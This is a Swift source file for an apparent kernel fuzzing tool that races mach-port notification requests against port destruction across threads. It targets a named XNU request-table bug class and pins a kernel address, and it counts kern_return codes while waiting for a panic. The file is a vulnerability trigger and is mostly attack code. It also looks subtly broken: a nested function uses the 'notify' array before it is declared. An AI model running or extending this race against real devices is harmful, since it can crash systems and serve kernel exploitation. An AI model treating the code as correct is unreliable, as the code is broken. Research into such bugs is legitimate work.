import Darwin
import Foundation

/// Bounded mach-port notification stress for ipc_port request-table (112507 class).
/// Registers DEAD_NAME / NO_SENDERS notifies while another thread grows/shrinks
/// the table. Diagnostic only: counts kern_return values; does not claim a write.
enum IpcPortProbe {
    // mach/notify.h (current XNU): MACH_NOTIFY_FIRST = 0100 octal = 64
    // (0100000 is the historic value — kernel returns KERN_INVALID_VALUE / 0x12)
    private static let NOTIFY_FIRST: mach_msg_id_t = 0o100
    private static let NOTIFY_SEND_POSSIBLE: mach_msg_id_t = NOTIFY_FIRST + 0o002
    private static let NOTIFY_PORT_DESTROYED: mach_msg_id_t = NOTIFY_FIRST + 0o005
    private static let NOTIFY_NO_SENDERS: mach_msg_id_t = NOTIFY_FIRST + 0o006
    private static let NOTIFY_DEAD_NAME: mach_msg_id_t = NOTIFY_FIRST + 0o010

    private static let MAKE_SEND: mach_msg_type_name_t = 20
    private static let MAKE_SEND_ONCE: mach_msg_type_name_t = 21

    static func run(ops: Int = 2500, threads: Int = 2) -> [String] {
        var lines = [
            "ipcfuzz — ipc_port request-table notify stress (112507 / Site-2)",
            "  host pin: kernel fn 0xfffffff00a215050 (discarded-bounds str) [O]",
            "  ops=\(ops) threads=\(threads) — bounded, not a write PoC",
        ]
        var krHist: [Int32: Int] = [:]
        let lock = NSLock()
        var stop = false
        func shouldStop() -> Bool {
            lock.lock(); defer { lock.unlock() }
            return stop
        }
        func keepNotify(_ port: mach_port_t) {
            lock.lock()
            notify.append(port)
            let drop: mach_port_t = notify.count > 48 ? notify.removeFirst() : 0
            lock.unlock()
            if drop != 0 { mach_port_destroy(mach_task_self_, drop) }
        }
        func tally(_ kr: kern_return_t) {
            lock.lock(); krHist[kr, default: 0] += 1; lock.unlock()
        }

        // Sequential grow: many live notifies so the request table is non-trivial.
        var live: [mach_port_t] = []
        var notify: [mach_port_t] = []
        let grow = min(256, max(32, ops / 20))
        for _ in 0..<grow {
            var p: mach_port_t = 0
            var n: mach_port_t = 0
            guard mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &p) == KERN_SUCCESS,
                  mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &n) == KERN_SUCCESS else {
                continue
            }
            _ = mach_port_insert_right(mach_task_self_, p, p, MAKE_SEND)
            var prev: mach_port_t = 0
            let kr = mach_port_request_notification(
                mach_task_self_, p, NOTIFY_DEAD_NAME, 0,
                n, MAKE_SEND_ONCE, &prev)
            tally(kr)
            if kr == KERN_SUCCESS {
                live.append(p)
                notify.append(n)
            } else {
                mach_port_destroy(mach_task_self_, p)
                mach_port_destroy(mach_task_self_, n)
            }
        }
        lines.append("  sequential DEAD_NAME: live=\(live.count)/\(grow)")

        // Replace-storm on stable ports (exercises request-table slot churn / prev notify).
        var replaceRounds = 0
        for p in live.prefix(24) {
            var prevNotify: mach_port_t = 0
            for _ in 0..<48 {
                var n: mach_port_t = 0
                guard mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &n) == KERN_SUCCESS else {
                    continue
                }
                var prev: mach_port_t = 0
                let msgid: mach_msg_id_t = (replaceRounds % 2 == 0) ? NOTIFY_DEAD_NAME : NOTIFY_NO_SENDERS
                let kr = mach_port_request_notification(
                    mach_task_self_, p, msgid, 0, n, MAKE_SEND_ONCE, &prev)
                tally(kr)
                replaceRounds += 1
                if kr == KERN_SUCCESS {
                    if prev != 0 { mach_port_destroy(mach_task_self_, prev) }
                    if prevNotify != 0 && prevNotify != prev { mach_port_destroy(mach_task_self_, prevNotify) }
                    prevNotify = n
                } else {
                    mach_port_destroy(mach_task_self_, n)
                }
            }
            if prevNotify != 0 { notify.append(prevNotify) }
        }
        lines.append("  replace-storm rounds=\(replaceRounds) on \(min(24, live.count)) ports")

        // Extra notify kinds on a subset (send-possible / no-senders / destroyed).
        for (i, p) in live.prefix(32).enumerated() {
            var n: mach_port_t = 0
            guard mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &n) == KERN_SUCCESS else { continue }
            var prev: mach_port_t = 0
            let msgid: mach_msg_id_t
            switch i % 3 {
            case 0: msgid = NOTIFY_NO_SENDERS
            case 1: msgid = NOTIFY_SEND_POSSIBLE
            default: msgid = NOTIFY_PORT_DESTROYED
            }
            let kr = mach_port_request_notification(
                mach_task_self_, p, msgid, 0, n, MAKE_SEND_ONCE, &prev)
            tally(kr)
            if kr == KERN_SUCCESS {
                notify.append(n)
            } else {
                mach_port_destroy(mach_task_self_, n)
            }
        }

        // Destroy-race: replace notifies on ports while another thread destroys the same port.
        var racePorts: [mach_port_t] = []
        let raceN = min(48, max(16, ops / 400))
        for _ in 0..<raceN {
            var p: mach_port_t = 0
            var n: mach_port_t = 0
            guard mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &p) == KERN_SUCCESS,
                  mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &n) == KERN_SUCCESS else { continue }
            _ = mach_port_insert_right(mach_task_self_, p, p, MAKE_SEND)
            var prev: mach_port_t = 0
            let kr = mach_port_request_notification(
                mach_task_self_, p, NOTIFY_DEAD_NAME, 0, n, MAKE_SEND_ONCE, &prev)
            tally(kr)
            if kr == KERN_SUCCESS {
                racePorts.append(p)
                keepNotify(n)
                if prev != 0 { mach_port_destroy(mach_task_self_, prev) }
            } else {
                mach_port_destroy(mach_task_self_, p)
                mach_port_destroy(mach_task_self_, n)
            }
        }
        lines.append("  destroy-race pool=\(racePorts.count) ports")

        let group = DispatchGroup()
        let nthreads = max(1, min(threads, 6))
        let per = max(1, ops / nthreads)
        let destroyRaceRounds = min(8000, max(500, ops / 4))
        if !racePorts.isEmpty && nthreads >= 2 {
            group.enter()
            DispatchQueue.global(qos: .userInitiated).async {
                defer { group.leave() }
                for i in 0..<destroyRaceRounds {
                    if shouldStop() { break }
                    lock.lock()
                    let idx = racePorts.isEmpty ? -1 : i % racePorts.count
                    let p = idx >= 0 ? racePorts[idx] : mach_port_t(0)
                    lock.unlock()
                    if p == 0 { continue }
                    var n: mach_port_t = 0
                    if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &n) != KERN_SUCCESS { continue }
                    var prev: mach_port_t = 0
                    let msgid: mach_msg_id_t = (i % 3 == 0) ? NOTIFY_DEAD_NAME : NOTIFY_NO_SENDERS
                    let kr = mach_port_request_notification(
                        mach_task_self_, p, msgid, 0, n, MAKE_SEND_ONCE, &prev)
                    tally(kr)
                    if kr == KERN_SUCCESS {
                        keepNotify(n)
                        if prev != 0 { mach_port_destroy(mach_task_self_, prev) }
                    } else {
                        mach_port_destroy(mach_task_self_, n)
                    }
                }
            }
            group.enter()
            DispatchQueue.global(qos: .userInitiated).async {
                defer { group.leave() }
                for _ in 0..<destroyRaceRounds {
                    if shouldStop() { break }
                    lock.lock()
                    guard !racePorts.isEmpty else { lock.unlock(); continue }
                    let p = racePorts.removeFirst()
                    lock.unlock()
                    mach_port_destroy(mach_task_self_, p)
                    var np: mach_port_t = 0
                    var nn: mach_port_t = 0
                    if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &np) != KERN_SUCCESS { continue }
                    if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &nn) != KERN_SUCCESS {
                        mach_port_destroy(mach_task_self_, np)
                        continue
                    }
                    _ = mach_port_insert_right(mach_task_self_, np, np, MAKE_SEND)
                    var prev: mach_port_t = 0
                    let kr = mach_port_request_notification(
                        mach_task_self_, np, NOTIFY_DEAD_NAME, 0, nn, MAKE_SEND_ONCE, &prev)
                    tally(kr)
                    lock.lock()
                    if kr == KERN_SUCCESS {
                        racePorts.append(np)
                        keepNotify(nn)
                    } else {
                        mach_port_destroy(mach_task_self_, np)
                        mach_port_destroy(mach_task_self_, nn)
                    }
                    lock.unlock()
                }
            }
        }

        for t in 0..<nthreads {
            group.enter()
            DispatchQueue.global(qos: .userInitiated).async {
                defer { group.leave() }
                for i in 0..<per {
                    if shouldStop() { break }
                    if t % 2 == 0 {
                        // Grow / replace: alloc, notify, destroy immediately (table churn).
                        var p: mach_port_t = 0
                        var n: mach_port_t = 0
                        if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &p) != KERN_SUCCESS {
                            continue
                        }
                        if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &n) != KERN_SUCCESS {
                            mach_port_destroy(mach_task_self_, p)
                            continue
                        }
                        _ = mach_port_insert_right(mach_task_self_, p, p, MAKE_SEND)
                        var prev: mach_port_t = 0
                        let msgid = (i % 2 == 0) ? NOTIFY_DEAD_NAME : NOTIFY_NO_SENDERS
                        let kr = mach_port_request_notification(
                            mach_task_self_, p, msgid, 0, n, MAKE_SEND_ONCE, &prev)
                        tally(kr)
                        mach_port_destroy(mach_task_self_, p)
                        mach_port_destroy(mach_task_self_, n)
                    } else {
                        // Shrink live set while other thread churns names.
                        lock.lock()
                        let victim = live.isEmpty ? mach_port_t(0) : live.removeFirst()
                        lock.unlock()
                        if victim != 0 {
                            mach_port_destroy(mach_task_self_, victim)
                        }
                        var p: mach_port_t = 0
                        if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &p) == KERN_SUCCESS {
                            _ = mach_port_insert_right(mach_task_self_, p, p, MAKE_SEND)
                            lock.lock()
                            live.append(p)
                            let drop: mach_port_t = live.count > 64 ? live.removeFirst() : 0
                            lock.unlock()
                            if drop != 0 { mach_port_destroy(mach_task_self_, drop) }
                        }
                    }
                }
            }
        }
        let raceSec = min(20, max(8, ops / 2000))
        let wait = group.wait(timeout: .now() + .seconds(raceSec))
        lock.lock(); stop = true; lock.unlock()
        _ = group.wait(timeout: .now() + 3)
        lines.append(wait == .timedOut ? "  race: TIMEOUT (\(raceSec)s cap, workers stopped)" : "  race: joined (\(raceSec)s cap)")

        lock.lock()
        let leftover = live
        live.removeAll()
        lock.unlock()
        for p in leftover { mach_port_destroy(mach_task_self_, p) }
        for n in notify { mach_port_destroy(mach_task_self_, n) }

        let ok = krHist[KERN_SUCCESS, default: 0]
        let total = krHist.values.reduce(0, +)
        lines.append("  kern_return histogram (\(total) calls):")
        for (kr, n) in krHist.sorted(by: { $0.key < $1.key }) {
            let name: String
            switch kr {
            case 0: name = "KERN_SUCCESS"
            case 4: name = "KERN_INVALID_ARGUMENT"
            case 15: name = "KERN_INVALID_NAME"
            case 16: name = "KERN_INVALID_TASK"
            case 17: name = "KERN_INVALID_RIGHT"
            case 18: name = "KERN_INVALID_VALUE"
            case 5: name = "KERN_FAILURE"
            default: name = "?"
            }
            lines.append(String(format: "    kr=%#x (%@) count=%d", UInt32(bitPattern: kr), name, n))
        }
        lines.append("  KERN_SUCCESS=\(ok)/\(total)")
        lines.append("  survived=yes  (process still here — no kernel abort observed)")
        lines.append("  note: a hit would be a kernel panic/abort, not a userspace kr [I]")
        return lines
    }
}
